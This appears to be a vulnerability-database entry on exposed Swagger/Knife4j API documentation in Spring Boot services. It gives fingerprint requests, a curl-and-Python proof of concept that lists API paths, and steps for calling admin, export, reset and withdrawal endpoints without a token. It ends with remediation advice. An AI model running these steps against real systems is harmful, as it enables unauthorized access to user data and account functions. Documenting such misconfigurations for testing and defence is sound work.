---
title: Swagger / Knife4j API Documentation Exposure → Direct Unauthorized API Access
cve: None (configuration flaw)
severity: high
cvss: 8.3
product: Spring Boot family (swagger2/3, knife4j, springdoc)
versions: Any
ports: 80, 443, 8080
keywords: swagger, knife4j, springdoc, documentation, unauthorized, api
entry: /v2/api-docs  /doc.html  /swagger-ui/index.html
verified: false
sources: Compiled from public sources (configuration flaw category)
---

## Fingerprint

```
GET /v2/api-docs            → 200 JSON
GET /v3/api-docs            → 200 JSON
GET /doc.html               → knife4j page
GET /swagger-ui/index.html  → swagger page
```

## Prerequisites

- Documentation endpoints not disabled in production.

## PoC

```bash
# 1) Pull the full API inventory
for p in /v2/api-docs /v3/api-docs /v2/api-docs?group=default /doc.html; do
  echo "== $p"; curl -s -o /tmp/d.json -w '%{http_code} %{size_download}\n' "https://target$p"
done

# 2) Parse out paths and parameters
python3 - <<'PY'
import json
d=json.load(open('/tmp/d.json'))
for p,ops in d.get('paths',{}).items():
    for m in ops: print(m.upper(), p)
PY

# 3) Pick "admin-type" endpoints and hit them directly (no token)
curl -s 'https://target/api/admin/user/list?page=1' | head -c 200
# Verdict: 200 with data = unauthorized access
```

## Exploitation Steps

1. First pull the documentation (read-only);
2. Filter paths for `admin|manage|export|reset|withdraw|balance`;
3. Hit them once without a token, then once with a regular member token;
4. A hit means bulk unauthorized API access — when writing the report, note the number of writable endpoints exposed;
5. Evidence: documentation returns 200 + one unauthorized endpoint response.

## Remediation and Mitigation

- Disable swagger/knife4j in production (`springfox.documentation.enabled=false`); keep documentation internal-only;
- Enforce authentication uniformly at the gateway; do not rely on frontend hiding.

## References

- OWASP API8: Security Misconfiguration.
